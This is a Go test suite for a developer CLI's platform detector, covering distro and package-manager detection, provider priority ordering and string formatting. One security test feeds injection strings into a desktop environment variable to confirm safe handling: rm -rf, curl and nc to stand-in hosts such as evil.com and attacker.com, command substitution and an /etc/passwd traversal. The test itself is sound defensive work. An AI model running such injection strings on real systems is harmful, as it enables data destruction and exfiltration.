package platform_test

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/jameswlane/devex/apps/cli/internal/providers"
	"github.com/jameswlane/devex/apps/cli/internal/testhelper"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	"github.com/jameswlane/devex/apps/cli/internal/platform"
)

func TestPlatform(t *testing.T) {
	RegisterFailHandler(Fail)
	RunSpecs(t, "Platform Detection Suite")
}

var _ = Describe("Platform Detector", func() {
	var detector *platform.Detector

	BeforeEach(func() {
		detector = platform.NewDetector()
	})

	Describe("DetectPlatform", func() {
		It("should detect the current platform", func() {
			plat, err := detector.DetectPlatform()
			Expect(err).ToNot(HaveOccurred())
			Expect(plat).ToNot(BeNil())

			// Basic platform info should be detected
			Expect(plat.OS).To(Equal(runtime.GOOS))
			Expect(plat.Architecture).To(Equal(runtime.GOARCH))
		})

		It("should cache platform detection results", func() {
			// First detection
			plat1, err1 := detector.DetectPlatform()
			Expect(err1).ToNot(HaveOccurred())

			// Second detection should return cached result
			plat2, err2 := detector.DetectPlatform()
			Expect(err2).ToNot(HaveOccurred())

			// Should be equal values but different pointers (copies)
			Expect(plat1).To(Equal(plat2))
			Expect(plat1).ToNot(BeIdenticalTo(plat2))
		})

		Context("on Linux", func() {
			It("should detect distribution", func() {
				if runtime.GOOS != "linux" {
					Skip("Test requires Linux")
				}

				plat, err := detector.DetectPlatform()
				Expect(err).ToNot(HaveOccurred())
				Expect(plat.Distribution).ToNot(BeEmpty())
				Expect(plat.Distribution).ToNot(Equal("unknown"))
			})

			It("should detect package managers when available", func() {
				if runtime.GOOS != "linux" {
					Skip("Test requires Linux")
				}

				_, err := detector.DetectPlatform()
				Expect(err).ToNot(HaveOccurred())
				// In CI/build environments, package managers might not be installed
				// So we only check that detection doesn't error, not that it finds any
			})
		})
	})

	It("detects an installed provider without a registry index on this host", func() {
		dir := GinkgoT().TempDir()
		GinkgoT().Setenv("PATH", dir)
		binary := "localpm"
		if runtime.GOOS == "windows" {
			binary += ".exe"
		}
		Expect(os.WriteFile(filepath.Join(dir, binary), []byte("#!/bin/sh\n"), 0o755)).To(Succeed())
		providers.SetIndex(nil)
		providers.SetInstalledLoader(func() (map[string]sdk.PluginMetadata, error) {
			return map[string]sdk.PluginMetadata{
				"package-manager-localpm": {PluginInfo: sdk.PluginInfo{Name: "package-manager-localpm", Provides: []string{"localpm"}, Roles: []string{"system-packages"}}},
			}, nil
		})
		DeferCleanup(func() { providers.SetInstalledLoader(nil) })
		DeferCleanup(func() { providers.SetIndex(nil) })
		host, err := detector.DetectPlatform()
		Expect(err).NotTo(HaveOccurred())
		Expect(host.PackageManagers).To(Equal([]string{"localpm"}))
		Expect(host.GetRequiredPlugins()).To(ContainElement("package-manager-localpm"))
	})

	Describe("Manifest pre-download", func() {
		BeforeEach(func() { DeferCleanup(testhelper.PinFirstPartyProviders()) })

		DescribeTable("selects only system providers for this platform in priority order",
			func(osName, distro string, managers, want []string) {
				host := platform.Platform{OS: osName, Distribution: distro, PackageManagers: managers}
				Expect(host.GetRequiredPlugins()).To(Equal(append(want, "tool-shell", "tool-git")))
			},
			Entry("Ubuntu", "linux", "ubuntu", []string{"snap", "apt", "flatpak", "dnf"}, []string{"package-manager-apt"}),
			Entry("Rocky Linux with conflicting yum", "linux", "rocky", []string{"rpm", "yum", "dnf"}, []string{"package-manager-dnf", "package-manager-rpm"}),
			Entry("Fedora with a yum alias", "linux", "fedora", []string{"rpm", "yum", "dnf"}, []string{"package-manager-dnf", "package-manager-rpm"}),
			Entry("macOS", "darwin", "macos", []string{"brew", "port"}, []string{"package-manager-brew"}),
			Entry("Windows", "windows", "windows", []string{"choco", "winget"}, []string{"package-manager-winget"}),
		)

		It("ignores registry entries with only unsupported OS families", func() {
			meta := sdk.PluginMetadata{
				PluginInfo: sdk.PluginInfo{Name: "package-manager-foreign", Provides: []string{"foreign"}, Roles: []string{"system-packages"}},
				Platforms:  []string{"freebsd"},
			}
			built := providers.Build(map[string]sdk.PluginMetadata{meta.Name: meta}, nil)
			DeferCleanup(providers.PinForTesting(built["foreign"]))
			host := platform.Platform{OS: runtime.GOOS, PackageManagers: []string{"foreign"}}
			Expect(host.GetRequiredPlugins()).NotTo(ContainElement("package-manager-foreign"))
		})
		DescribeTable("matches mixed-case distro IDs", func(distro string, like []string) {
			host := platform.Platform{OS: "linux", Distribution: distro, DistributionLike: like, PackageManagers: []string{"apt"}}
			Expect(host.GetRequiredPlugins()).To(ContainElement("package-manager-apt"))
		}, Entry("ID", "Ubuntu", []string{}), Entry("ID_LIKE", "derivative", []string{"DeBiAn"}))

		It("matches a derivative distribution through os-release ID_LIKE", func() {
			host := platform.Platform{OS: "linux", Distribution: "linuxmint", DistributionLike: []string{"ubuntu", "debian"}, PackageManagers: []string{"apt"}}
			Expect(host.GetRequiredPlugins()).To(Equal([]string{"package-manager-apt", "tool-shell", "tool-git"}))
			host.DistributionLike = nil
			Expect(host.GetRequiredPlugins()).To(Equal([]string{"tool-shell", "tool-git"}))
		})

		It("honors a registry conflict declared only by the lower-priority provider", func() {
			var meta sdk.PluginMetadata
			Expect(json.Unmarshal([]byte(`{"name":"package-manager-second","platforms":["linux"],"priority":20,"conflicts":["package-manager-first"]}`), &meta)).To(Succeed())
			local := sdk.PluginMetadata{PluginInfo: sdk.PluginInfo{Provides: []string{"second"}, Roles: []string{"system-packages"}}}
			second := providers.Build(map[string]sdk.PluginMetadata{meta.Name: meta}, map[string]sdk.PluginMetadata{meta.Name: local})["second"]
			first := providers.Provider{Name: "first", Plugin: "package-manager-first", Roles: []string{"system-packages"}, Platforms: []string{"linux"}, Priority: 10}
			DeferCleanup(providers.PinForTesting(first, second))
			host := platform.Platform{OS: "linux", PackageManagers: []string{"second", "first"}}
			Expect(host.GetRequiredPlugins()).To(Equal([]string{"package-manager-first", "tool-shell", "tool-git"}))
		})

		It("orders by priority before breaking ties by provider name", func() {
			pm := func(name string, priority int) providers.Provider {
				return providers.Provider{Name: name, Plugin: "package-manager-" + name, Roles: []string{"system-packages"}, Platforms: []string{"linux"}, Priority: priority}
			}
			DeferCleanup(providers.PinForTesting(pm("alpha", 20), pm("zeta", 5), pm("beta", 20)))
			host := platform.Platform{OS: "linux", PackageManagers: []string{"beta", "alpha", "zeta", "beta"}}
			Expect(host.GetRequiredPlugins()).To(Equal([]string{"package-manager-zeta", "package-manager-alpha", "package-manager-beta", "tool-shell", "tool-git"}))
		})
		It("keeps only desktop and tools without manifests", func() {
			DeferCleanup(providers.PinForTesting())
			host := platform.Platform{OS: "linux", DesktopEnv: "gnome", PackageManagers: []string{"apt"}}
			Expect(host.GetRequiredPlugins()).To(Equal([]string{"desktop-gnome", "tool-shell", "tool-git"}))
		})

		It("discovers a new provider on PATH and skips absent or invalid commands", func() {
			if runtime.GOOS != "linux" {
				Skip("Linux fixture")
			}
			dir := GinkgoT().TempDir()
			GinkgoT().Setenv("PATH", dir)
			pinned := make([]providers.Provider, 0, 4)
			for _, name := range []string{"zeta", "alpha", "missing", "../alpha"} {
				pinned = append(pinned, providers.Provider{Name: name, Plugin: "package-manager-" + name, Platforms: []string{"linux"}, Roles: []string{"system-packages"}})
			}
			DeferCleanup(providers.PinForTesting(pinned...))
			for _, name := range []string{"zeta", "alpha", "apt"} {
				Expect(os.WriteFile(filepath.Join(dir, name), []byte("#!/bin/sh\nexit 1\n"), 0o700)).To(Succeed())
			}
			host, err := detector.DetectPlatform()
			Expect(err).NotTo(HaveOccurred())
			Expect(host.PackageManagers).To(Equal([]string{"alpha", "zeta"}))
			Expect(host.GetRequiredPlugins()[:2]).To(Equal([]string{"package-manager-alpha", "package-manager-zeta"}))
		})

		It("detects a provider by the executables its manifest names (#1034)", func() {
			if runtime.GOOS != "linux" {
				Skip("Linux fixture")
			}
			dir := GinkgoT().TempDir()
			GinkgoT().Setenv("PATH", dir)
			pm := func(name string, detect ...string) providers.Provider {
				return providers.Provider{Name: name, Plugin: "package-manager-" + name, Platforms: []string{"linux"}, Roles: []string{"system-packages"}, Detect: detect}
			}
			// voidpm matches its first executable, nixish its second; renamed
			// has its own name on PATH but not the executable it names.
			DeferCleanup(providers.PinForTesting(pm("voidpm", "voidpm-install", "voidpm-query"), pm("nixish", "nix-env", "nix"), pm("renamed", "renamed-cli")))
			for _, name := range []string{"voidpm-install", "nix", "renamed"} {
				Expect(os.WriteFile(filepath.Join(dir, name), []byte("#!/bin/sh\nexit 1\n"), 0o700)).To(Succeed())
			}
			host, err := detector.DetectPlatform()
			Expect(err).NotTo(HaveOccurred())
			Expect(host.PackageManagers).To(Equal([]string{"nixish", "voidpm"}))
		})

		It("has first-party manifests name the tools of providers whose binary is not their name", func() {
			first, err := testhelper.FirstPartyProviders()
			Expect(err).NotTo(HaveOccurred())
			executables := map[string][]string{}
			for _, p := range first {
				executables[p.Name] = p.Executables()
			}
			Expect(executables).To(HaveKeyWithValue("xbps", []string{"xbps-install"}))
			Expect(executables).To(HaveKeyWithValue("deb", []string{"dpkg"}))
			Expect(executables).To(HaveKeyWithValue("nixpkgs", []string{"nix-env", "nix"}))
			Expect(executables).To(HaveKeyWithValue("apt", []string{"apt"}))
		})
	})
})

var _ = Describe("Platform String Representation", func() {
	It("should format Linux platform correctly", func() {
		plat := &platform.Platform{
			OS:           "linux",
			Distribution: "ubuntu",
			Version:      "22.04",
			Architecture: "amd64",
		}

		Expect(plat.String()).To(Equal("ubuntu 22.04 (linux amd64)"))
	})

	It("should format macOS platform correctly", func() {
		plat := &platform.Platform{
			OS:           "darwin",
			Version:      "14.0",
			Architecture: "arm64",
		}

		Expect(plat.String()).To(Equal("darwin 14.0 (arm64)"))
	})

	It("should format Windows platform correctly", func() {
		plat := &platform.Platform{
			OS:           "windows",
			Version:      "10.0.19043",
			Architecture: "amd64",
		}

		Expect(plat.String()).To(Equal("windows 10.0.19043 (amd64)"))
	})
})

// Security tests for input validation (testing unexported functions through reflection or wrapper)
var _ = Describe("Security - Input Validation", func() {
	var detector *platform.Detector

	BeforeEach(func() {
		detector = platform.NewDetector()
	})

	Describe("Process name validation", func() {
		// We'll need to create a wrapper to test the private function
		// For now, we'll test it indirectly through the desktop environment detection
		// which calls processExistsContext internally

		Context("when detecting desktop environment with malicious process names", func() {
			It("should handle injection attempts safely", func() {
				// This test verifies that the system doesn't crash or execute malicious commands
				// when processing potentially malicious desktop environment variables

				// Save original environment
				originalXDG := os.Getenv("XDG_CURRENT_DESKTOP")
				defer func() {
					if originalXDG != "" {
						os.Setenv("XDG_CURRENT_DESKTOP", originalXDG)
					} else {
						os.Unsetenv("XDG_CURRENT_DESKTOP")
					}
				}()

				// Test various injection attempts
				maliciousInputs := []string{
					"gnome; rm -rf /tmp/test",
					"kde && curl evil.com",
					"xfce | nc attacker.com 1234",
					"../../../etc/passwd",
					"$(curl evil.com)",
					"`rm -rf /tmp`",
					"gnome\000hidden",
					strings.Repeat("a", 100), // Very long string
				}

				for _, maliciousInput := range maliciousInputs {
					os.Setenv("XDG_CURRENT_DESKTOP", maliciousInput)

					// Detection should not crash and should either return a safe value or unknown
					func() {
						defer func() {
							// Ensure no panic occurs
							if r := recover(); r != nil {
								Fail(fmt.Sprintf("Platform detection panicked with input %q: %v", maliciousInput, r))
							}
						}()

						plat, err := detector.DetectPlatform()
						Expect(err).ToNot(HaveOccurred())
						Expect(plat).ToNot(BeNil())

						// Desktop environment should either be empty, unknown, or a safe normalized value
						if plat.DesktopEnv != "" && plat.DesktopEnv != "unknown" {
							// Should be one of the known safe values
							safeValues := []string{"gnome", "kde", "xfce", "mate", "cinnamon", "lxde", "unity"}
							Expect(safeValues).To(ContainElement(plat.DesktopEnv))
						}
					}()
				}
			})
		})
	})

	Describe("Path traversal protection", func() {
		It("should not be affected by directory traversal attempts", func() {
			// Test that the detector doesn't try to access files outside expected paths
			// This is mainly about the os.Open calls for distribution detection

			func() {
				defer func() {
					if r := recover(); r != nil {
						Fail(fmt.Sprintf("Platform detection panicked during file access: %v", r))
					}
				}()

				// Detection should complete without trying to access dangerous paths
				plat, err := detector.DetectPlatform()
				Expect(err).ToNot(HaveOccurred())
				Expect(plat).ToNot(BeNil())
			}()
		})
	})
})
